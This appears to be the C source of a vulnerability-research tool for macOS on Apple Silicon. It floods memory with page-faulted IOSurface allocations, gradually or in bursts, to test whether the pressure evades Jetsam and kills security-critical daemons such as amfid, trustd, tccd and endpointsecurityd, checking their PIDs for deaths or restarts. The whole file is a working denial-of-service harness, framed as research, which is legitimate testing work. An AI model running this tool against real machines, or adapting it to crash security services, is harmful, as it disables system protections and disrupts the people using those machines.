/*
 * iosurface_jetsam — IOSurface Jetsam Bypass DoS Research Tool
 *
 * Tests whether IOSurface-backed memory allocations can cause memory pressure
 * that evades or overwhelms Jetsam, potentially crashing security-critical daemons.
 *
 * Phase 7.4 of Apple Silicon vulnerability research.
 * Target: MacBook Neo (A18 Pro / t8140), macOS 26 Tahoe
 *
 * Usage:
 *   ./iosurface_jetsam allocate <count_mb>   — Allocate+lock IOSurfaces (causes page faults)
 *   ./iosurface_jetsam burst <count_mb>      — Burst allocation (all at once, rapid faulting)
 *   ./iosurface_jetsam monitor               — Monitor memory state and daemon health
 *   ./iosurface_jetsam stress <count_mb>     — Allocate, fault, monitor daemons, then release
 */

#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach/mach.h>
#include <mach/vm_statistics.h>
#include <sys/sysctl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>

#define MAX_SURFACES 256
#define PAGE_SIZE 16384  /* 16K pages on arm64 */

static IOSurfaceRef surfaces[MAX_SURFACES];
static int surface_count = 0;
static volatile sig_atomic_t stop_flag = 0;

static void sigint_handler(int sig) {
    stop_flag = 1;
}

/* Get memory statistics */
static void get_memory_stats(uint64_t *free_mb, uint64_t *active_mb,
                             uint64_t *inactive_mb, uint64_t *wired_mb,
                             uint64_t *compressed_mb, uint64_t *total_mb) {
    vm_statistics64_data_t vmstat;
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    host_statistics64(mach_host_self(), HOST_VM_INFO64,
                      (host_info64_t)&vmstat, &count);

    uint64_t page_size = PAGE_SIZE;
    *free_mb = (vmstat.free_count * page_size) / (1024 * 1024);
    *active_mb = (vmstat.active_count * page_size) / (1024 * 1024);
    *inactive_mb = (vmstat.inactive_count * page_size) / (1024 * 1024);
    *wired_mb = (vmstat.wire_count * page_size) / (1024 * 1024);
    *compressed_mb = (vmstat.compressor_page_count * page_size) / (1024 * 1024);

    int64_t phys;
    size_t phys_len = sizeof(phys);
    sysctlbyname("hw.memsize", &phys, &phys_len, NULL, 0);
    *total_mb = phys / (1024 * 1024);
}

static void print_memory_state(const char *label) {
    uint64_t free_mb, active_mb, inactive_mb, wired_mb, compressed_mb, total_mb;
    get_memory_stats(&free_mb, &active_mb, &inactive_mb, &wired_mb, &compressed_mb, &total_mb);

    printf("[%s] Memory: total=%lluMB free=%lluMB active=%lluMB inactive=%lluMB "
           "wired=%lluMB compressed=%lluMB\n",
           label, total_mb, free_mb, active_mb, inactive_mb, wired_mb, compressed_mb);
}

/* Security-critical daemons to monitor */
static const char *critical_daemons[] = {
    "amfid",
    "trustd",
    "secinitd",
    "securityd",
    "syspolicyd",
    "tccd",
    "sandboxd",
    "keybagd",
    "diskarbitrationd",
    "launchd",
    "kernelmanagerd",
    "endpointsecurityd",
    "cryptexd",
    "seld",
    "intelligenceflowd",
    "assistantd",
    "WindowServer",
    "loginwindow",
    NULL
};

/* Check if a daemon is running, return PID or 0 */
static pid_t check_daemon(const char *name) {
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "pgrep -x '%s' 2>/dev/null", name);
    FILE *fp = popen(cmd, "r");
    if (!fp) return 0;
    char buf[32];
    pid_t pid = 0;
    if (fgets(buf, sizeof(buf), fp)) {
        pid = (pid_t)atoi(buf);
    }
    pclose(fp);
    return pid;
}

/* Snapshot all critical daemon PIDs */
typedef struct {
    const char *name;
    pid_t pid;
    int was_running;
} daemon_state_t;

static daemon_state_t daemon_states[64];
static int daemon_state_count = 0;

static void snapshot_daemons(const char *label) {
    daemon_state_count = 0;
    printf("[%s] Daemon health check:\n", label);
    for (int i = 0; critical_daemons[i]; i++) {
        pid_t pid = check_daemon(critical_daemons[i]);
        daemon_states[i].name = critical_daemons[i];
        daemon_states[i].pid = pid;
        daemon_states[i].was_running = (pid > 0);
        daemon_state_count++;
        if (pid > 0) {
            printf("  [OK] %-25s PID %d\n", critical_daemons[i], pid);
        } else {
            printf("  [--] %-25s not running\n", critical_daemons[i]);
        }
    }
}

static void check_daemon_changes(const char *label) {
    printf("[%s] Daemon change detection:\n", label);
    int changes = 0;
    for (int i = 0; i < daemon_state_count; i++) {
        pid_t current = check_daemon(daemon_states[i].name);
        if (daemon_states[i].was_running && current == 0) {
            printf("  [KILLED] %-25s was PID %d, now GONE\n",
                   daemon_states[i].name, daemon_states[i].pid);
            changes++;
        } else if (daemon_states[i].was_running && current != daemon_states[i].pid) {
            printf("  [RESTARTED] %-25s was PID %d, now PID %d\n",
                   daemon_states[i].name, daemon_states[i].pid, current);
            changes++;
        }
    }
    if (changes == 0) {
        printf("  No daemon deaths or restarts detected\n");
    }
}

/* Create an IOSurface and lock it (causing page faults) */
static IOSurfaceRef create_and_lock_surface(int mb) {
    int width = 1024;
    int height = (mb * 1024 * 1024) / (width * 4);

    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);

    int bpr = width * 4;
    int alloc_size = bpr * height;

    CFNumberRef w = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &width);
    CFNumberRef h = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &height);
    CFNumberRef b = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &bpr);
    CFNumberRef s = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &alloc_size);
    int pf = 'BGRA';
    CFNumberRef p = CFNumberCreate(kCFAllocatorDefault, kCFNumberIntType, &pf);

    CFDictionarySetValue(props, kIOSurfaceWidth, w);
    CFDictionarySetValue(props, kIOSurfaceHeight, h);
    CFDictionarySetValue(props, kIOSurfaceBytesPerRow, b);
    CFDictionarySetValue(props, kIOSurfaceAllocSize, s);
    CFDictionarySetValue(props, kIOSurfacePixelFormat, p);

    IOSurfaceRef surface = IOSurfaceCreate(props);

    CFRelease(props);
    CFRelease(w); CFRelease(h); CFRelease(b); CFRelease(s); CFRelease(p);

    return surface;
}

/* Touch all pages of a surface to cause physical allocation */
static void fault_surface(IOSurfaceRef surface) {
    IOSurfaceLock(surface, 0, NULL);
    void *base = IOSurfaceGetBaseAddress(surface);
    size_t alloc_size = IOSurfaceGetAllocSize(surface);

    /* Touch every page to force physical allocation */
    volatile uint8_t *ptr = (volatile uint8_t *)base;
    for (size_t offset = 0; offset < alloc_size; offset += PAGE_SIZE) {
        ptr[offset] = 0xAA;
    }

    IOSurfaceUnlock(surface, 0, NULL);
}

static void release_all_surfaces(void) {
    for (int i = 0; i < surface_count; i++) {
        if (surfaces[i]) {
            CFRelease(surfaces[i]);
            surfaces[i] = NULL;
        }
    }
    surface_count = 0;
}

/* Command: allocate */
static void cmd_allocate(int total_mb) {
    int chunk_mb = 128;
    int count = total_mb / chunk_mb;
    if (count > MAX_SURFACES) count = MAX_SURFACES;
    if (count < 1) count = 1;

    printf("=== IOSurface Jetsam Bypass: Gradual Allocation ===\n");
    printf("Target: %d MB in %d x %d MB chunks\n\n", count * chunk_mb, count, chunk_mb);

    signal(SIGINT, sigint_handler);

    print_memory_state("before");
    snapshot_daemons("before");
    printf("\n");

    for (int i = 0; i < count && !stop_flag; i++) {
        surfaces[i] = create_and_lock_surface(chunk_mb);
        if (!surfaces[i]) {
            printf("[!] Failed to create surface %d\n", i);
            break;
        }
        surface_count = i + 1;

        /* Fault pages */
        fault_surface(surfaces[i]);

        printf("[alloc %d/%d] %d MB allocated+faulted (%d MB total)\n",
               i + 1, count, chunk_mb, (i + 1) * chunk_mb);
        print_memory_state("current");

        /* Brief pause to let system react */
        usleep(100000); /* 100ms */

        /* Check if we're getting killed */
        if (stop_flag) {
            printf("\n[!] Interrupted by signal\n");
            break;
        }
    }

    printf("\n");
    print_memory_state("after_alloc");
    check_daemon_changes("after_alloc");

    /* Hold for 5 seconds to observe steady state */
    printf("\n[*] Holding allocations for 5 seconds...\n");
    for (int i = 0; i < 5 && !stop_flag; i++) {
        sleep(1);
        printf("  %d/5...\n", i + 1);
    }

    check_daemon_changes("after_hold");

    /* Release */
    printf("\n[*] Releasing all surfaces...\n");
    release_all_surfaces();
    usleep(500000);
    print_memory_state("after_release");
    check_daemon_changes("after_release");
}

/* Command: burst — allocate everything rapidly */
static void cmd_burst(int total_mb) {
    int chunk_mb = 64;
    int count = total_mb / chunk_mb;
    if (count > MAX_SURFACES) count = MAX_SURFACES;
    if (count < 1) count = 1;

    printf("=== IOSurface Jetsam Bypass: BURST Allocation ===\n");
    printf("Target: %d MB in %d x %d MB chunks (rapid, no pause)\n\n",
           count * chunk_mb, count, chunk_mb);

    signal(SIGINT, sigint_handler);

    print_memory_state("before");
    snapshot_daemons("before");
    printf("\n");

    struct timespec start, end;
    clock_gettime(CLOCK_MONOTONIC, &start);

    /* Create all surfaces first (virtual only) */
    for (int i = 0; i < count && !stop_flag; i++) {
        surfaces[i] = create_and_lock_surface(chunk_mb);
        if (!surfaces[i]) {
            printf("[!] Creation failed at surface %d\n", i);
            count = i;
            break;
        }
        surface_count = i + 1;
    }

    printf("[*] Created %d surfaces (%d MB virtual)\n", count, count * chunk_mb);
    print_memory_state("after_create");

    /* Now fault ALL pages as fast as possible */
    printf("[*] Faulting all pages...\n");
    for (int i = 0; i < count && !stop_flag; i++) {
        fault_surface(surfaces[i]);
        if ((i + 1) % 10 == 0 || i == count - 1) {
            printf("  Faulted %d/%d (%d MB)\n", i + 1, count, (i + 1) * chunk_mb);
        }
    }

    clock_gettime(CLOCK_MONOTONIC, &end);
    double elapsed = (end.tv_sec - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;

    printf("\n[*] Burst complete in %.2f seconds\n", elapsed);
    print_memory_state("after_burst");
    check_daemon_changes("after_burst");

    /* Hold */
    printf("\n[*] Holding for 5 seconds...\n");
    for (int i = 0; i < 5 && !stop_flag; i++) {
        sleep(1);
    }
    check_daemon_changes("after_hold");

    /* Release */
    printf("\n[*] Releasing...\n");
    release_all_surfaces();
    usleep(500000);
    print_memory_state("after_release");
    check_daemon_changes("after_release");
}

/* Command: monitor */
static void cmd_monitor(void) {
    printf("=== IOSurface Jetsam Monitor ===\n");
    printf("(Press Ctrl+C to stop)\n\n");

    signal(SIGINT, sigint_handler);

    snapshot_daemons("initial");
    printf("\n");

    while (!stop_flag) {
        print_memory_state("monitor");
        check_daemon_changes("monitor");
        sleep(2);
    }
}

/* Command: stress — full test sequence */
static void cmd_stress(int total_mb) {
    int chunk_mb = 128;
    int count = total_mb / chunk_mb;
    if (count > MAX_SURFACES) count = MAX_SURFACES;

    printf("=== IOSurface Jetsam Bypass: Stress Test ===\n");
    printf("Strategy: allocate %d MB, fault pages, monitor daemons, release\n\n", count * chunk_mb);

    signal(SIGINT, sigint_handler);

    /* Phase 1: Baseline */
    printf("--- Phase 1: Baseline ---\n");
    print_memory_state("baseline");
    snapshot_daemons("baseline");

    /* Check jetsam memory limits for critical daemons */
    printf("\n[*] Checking jetsam memory limits...\n");
    for (int i = 0; critical_daemons[i]; i++) {
        if (daemon_states[i].pid > 0) {
            char cmd[256];
            snprintf(cmd, sizeof(cmd),
                     "launchctl print gui/501/com.apple.%s 2>/dev/null | grep -m1 'jetsam memory limit' || "
                     "launchctl print system/com.apple.%s 2>/dev/null | grep -m1 'jetsam memory limit'",
                     critical_daemons[i], critical_daemons[i]);
            FILE *fp = popen(cmd, "r");
            if (fp) {
                char buf[256];
                if (fgets(buf, sizeof(buf), fp)) {
                    /* Remove trailing newline */
                    char *nl = strchr(buf, '\n');
                    if (nl) *nl = 0;
                    printf("  %-25s %s\n", critical_daemons[i], buf);
                }
                pclose(fp);
            }
        }
    }

    /* Phase 2: Gradual allocation + faulting */
    printf("\n--- Phase 2: Gradual Allocation (%d x %d MB) ---\n", count, chunk_mb);
    for (int i = 0; i < count && !stop_flag; i++) {
        surfaces[i] = create_and_lock_surface(chunk_mb);
        if (!surfaces[i]) {
            printf("[!] Allocation failed at %d MB\n", (i + 1) * chunk_mb);
            count = i;
            break;
        }
        surface_count = i + 1;

        fault_surface(surfaces[i]);

        int total_allocated = (i + 1) * chunk_mb;
        printf("[%d/%d] +%dMB (total: %dMB) ", i + 1, count, chunk_mb, total_allocated);

        uint64_t free_mb, active_mb, inactive_mb, wired_mb, compressed_mb, total_ram;
        get_memory_stats(&free_mb, &active_mb, &inactive_mb, &wired_mb, &compressed_mb, &total_ram);
        printf("free=%lluMB comp=%lluMB\n", free_mb, compressed_mb);

        /* Check for daemon deaths every 512MB */
        if (total_allocated % 512 == 0) {
            check_daemon_changes("checkpoint");
        }

        usleep(50000); /* 50ms between chunks */
    }

    /* Phase 3: Hold and observe */
    printf("\n--- Phase 3: Hold Under Pressure ---\n");
    print_memory_state("pressure");
    check_daemon_changes("pressure");

    printf("[*] Holding for 10 seconds...\n");
    for (int i = 0; i < 10 && !stop_flag; i++) {
        sleep(1);
        if ((i + 1) % 3 == 0) {
            check_daemon_changes("hold");
        }
    }

    /* Phase 4: Check /Library/Logs/DiagnosticReports for jetsam reports */
    printf("\n--- Phase 4: Jetsam Report Check ---\n");
    FILE *fp = popen("ls -lt /Library/Logs/DiagnosticReports/JetsamEvent* 2>/dev/null | head -5", "r");
    if (fp) {
        char buf[512];
        int found = 0;
        while (fgets(buf, sizeof(buf), fp)) {
            printf("  %s", buf);
            found++;
        }
        pclose(fp);
        if (!found) printf("  No JetsamEvent reports found\n");
    }

    /* Phase 5: Release and check for post-release crashes */
    printf("\n--- Phase 5: Release ---\n");
    release_all_surfaces();
    usleep(1000000); /* 1 second for system to stabilize */
    print_memory_state("released");
    check_daemon_changes("released");

    printf("\n=== Test Complete ===\n");
}

static void usage(void) {
    printf("Usage: iosurface_jetsam <command> [args]\n\n");
    printf("Commands:\n");
    printf("  allocate <MB>  — Gradual allocation+faulting (e.g., 4096 for 4GB)\n");
    printf("  burst <MB>     — Rapid burst allocation+faulting\n");
    printf("  monitor        — Monitor daemon health continuously\n");
    printf("  stress <MB>    — Full stress test with daemon monitoring\n");
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        usage();
        return 1;
    }

    if (strcmp(argv[1], "allocate") == 0) {
        int mb = argc > 2 ? atoi(argv[2]) : 4096;
        cmd_allocate(mb);
    } else if (strcmp(argv[1], "burst") == 0) {
        int mb = argc > 2 ? atoi(argv[2]) : 4096;
        cmd_burst(mb);
    } else if (strcmp(argv[1], "monitor") == 0) {
        cmd_monitor();
    } else if (strcmp(argv[1], "stress") == 0) {
        int mb = argc > 2 ? atoi(argv[2]) : 4096;
        cmd_stress(mb);
    } else {
        usage();
        return 1;
    }

    return 0;
}
